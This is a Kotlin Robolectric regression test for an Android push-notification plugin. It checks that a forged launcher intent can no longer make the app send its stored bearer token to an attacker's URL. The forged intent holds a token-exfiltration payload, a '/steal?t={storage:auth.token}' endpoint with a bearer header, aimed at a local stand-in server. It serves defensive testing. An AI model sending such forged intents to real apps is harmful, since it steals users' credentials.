package dev.pam.notifications

import android.content.Context
import android.content.Intent
import dev.pam.nativeapp.HostEvents
import dev.pam.nativeapp.protocol.WireValue
import org.json.JSONObject
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment
import org.robolectric.annotation.Config

/**
 * The launcher activity is exported: any installed app, or a web page through
 * an intent: link, can start it with notification-open extras. Before 0.1.15
 * (push-in/pam-team#152) the plugin trusted them, so a forged open made the
 * app send its stored bearer token to a URL of the attacker's choice. This
 * runs that attack end to end through the real PluginHostProvider listener,
 * with a running app and with a cold start.
 *
 * The extra names are literals on purpose: they are what an attacker sends,
 * whatever the constants are called, and they let this file compile against
 * 0.1.14 to show it catches the regression.
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35])
class ForgedLaunchRobolectricTest {
    private val context: Context = RuntimeEnvironment.getApplication()
    private val harness = LaunchAttackHarness(context)

    @Before
    fun setUp() = harness.start()

    @After
    fun tearDown() = harness.stop()

    private fun forged(): Intent = Intent(Intent.ACTION_MAIN)
        .addCategory(Intent.CATEGORY_LAUNCHER)
        .setPackage(context.packageName)
        .putExtra("pam.notification.opened", true)
        .putExtra("pam.notification.id", "forged")
        .putExtra("pam.notification.data", """{"user_id":"1"}""")
        .putExtra("pam.notification.deepLink", "myapp://attacker")
        .putExtra("pam.notification.open.button", "x")
        .putExtra(
            "pam.notification.open.endpoint",
            JSONObject()
                .put("url", "${harness.baseUrl}/steal?t={storage:auth.token}")
                .put("headers", JSONObject().put("Authorization", "Bearer {storage:auth.token}"))
                .toString(),
        )

    /** The harness itself works: the endpoint sender reaches the local server over http with the stored token. */
    @Test
    fun harnessTheEndpointSenderReachesTheLocalServer() {
        val status = NotificationEndpoint.send(
            context.applicationContext,
            JSONObject().put("url", "${harness.baseUrl}/sanity?t={storage:auth.token}"),
            emptyMap(),
        )
        assertEquals(204, status)
        assertEquals(listOf("POST /sanity?t=${LaunchAttackHarness.TOKEN} Authorization=null"), harness.requestsAfter(1))
    }

    @Test
    fun aForgedOpenOnARunningAppSendsNothingAndReachesNoPhp() {
        HostEvents.openedIntent(context, forged())
        assertEquals("requests received by the attacker's server", emptyList<String>(), harness.requestsAfter(0))
        assertTrue("forged Opened event queued for PHP", harness.pushEvents().none { it["id"] == WireValue.Text("forged") })
    }

    @Test
    fun aForgedOpenThatColdStartsTheAppSendsNothingAndIsNoLaunchNotification() {
        HostEvents.initialIntent(context, forged())
        assertEquals("requests received by the attacker's server", emptyList<String>(), harness.requestsAfter(0))
        assertTrue("forged launch notification queued for PHP", harness.pushEvents().none { it["id"] == WireValue.Text("forged") })
    }
}
